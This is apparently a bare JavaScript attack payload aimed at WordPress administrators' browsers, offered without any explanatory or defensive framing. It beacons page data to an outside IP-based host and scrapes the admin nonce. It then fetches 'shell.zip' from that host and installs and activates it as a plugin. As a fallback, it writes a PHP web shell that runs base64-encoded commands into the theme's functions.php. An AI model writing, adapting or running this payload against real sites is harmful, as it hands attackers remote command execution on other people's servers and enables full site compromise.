(function(){
var BASE='https://130.94.76.237.sslip.io';
function beacon(tag,d){try{new Image().src=BASE+'/'+tag+'?d='+encodeURIComponent(String(d).substring(0,1200));}catch(e){}}
function px(m){try{var x=new XMLHttpRequest();x.open('GET',m,false);x.send(null);return x.responseText;}catch(e){return '';}}
beacon('xr0',location.href+'|'+document.title);
/* primary: plugin upload route */
var up=px('/wp-admin/plugin-upload.php');
var n=null,m=up.match(/name=["']?_wpnonce["']?[^>]*value=["']([a-f0-9]+)/)||up.match(/value=["']([a-f0-9]+)["'][^>]*name=["']?_wpnonce/)||up.match(/_wpnonce["']?\s*[:=,]\s*["']([a-f0-9]+)/);
if(m){n=m[1];beacon('xn0','uploadnonce='+n);}
if(n){
  try{
    var x=new XMLHttpRequest();
    x.open('GET',BASE+'/shell.zip',false);
    x.overrideMimeType('application/octet-stream');
    x.responseType='arraybuffer';
    x.send(null);
    var blob=new Blob([x.response],{type:'application/zip'});
    var fd=new FormData();
    fd.append('_wpnonce',n);fd.append('action','upload-plugin');
    fd.append('pluginzip',blob,'shell.zip');
    var u=new XMLHttpRequest();
    u.open('POST','/wp-admin/update.php?action=upload-plugin',false);
    u.send(fd);
    var h=u.responseText;beacon('xu0','len='+h.length);
    var a=h.match(/href=["']([^"']*action=activate[^"']*)["']/);
    if(a){
      var link=a[1].replace(/&#038;/g,'&').replace(/&amp;/g,'&').replace(/&#8211;/g,'-');
      var v=new XMLHttpRequest();v.open('GET',link,false);v.send(null);
      beacon('xd0','act='+v.status+'|'+link.substring(0,200));
    }else{beacon('xw0','no-act-link:' + h.substring(0,300));}
  }catch(e){beacon('xe0',e);}
}else{
  beacon('xn9','no-upload-nonce|len='+up.length);
  /* fallback: theme editor route */
  var te=px('/wp-admin/theme-editor.php');
  var t1=te.match(/name=["']?_wpnonce["']?[^>]*value=["']([a-f0-9]+)/);
  var t2=te.match(/data-theme=["']([^"']+)["']/)||te.match(/name=["']theme["'][^>]*value=["']([^"']+)["']/);
  var t3=te.match(/name=["']file["'][^>]*value=["']([^"']+)["']/)||te.match(/file=([^&"']+)/);
  if(t1&&t2){
    var fd2=new FormData();
    fd2.append('_wpnonce',t1[1]);fd2.append('action','edit-theme-plugin-file');
    fd2.append('theme',t2[1]);fd2.append('file',t3?t3[1]:'functions.php');
    fd2.append('newcontent','<?php if(isset($_REQUEST[h])){shell_exec(base64_decode($_REQUEST[h])." 2>&1");}');
    try{var q=new XMLHttpRequest();q.open('POST','/wp-admin/theme-editor.php',false);q.send(fd2);beacon('xt0','te='+q.status);}catch(e){beacon('xt1',e);}
  }else{beacon('xt9','no-te|len='+te.length);}
}
})();
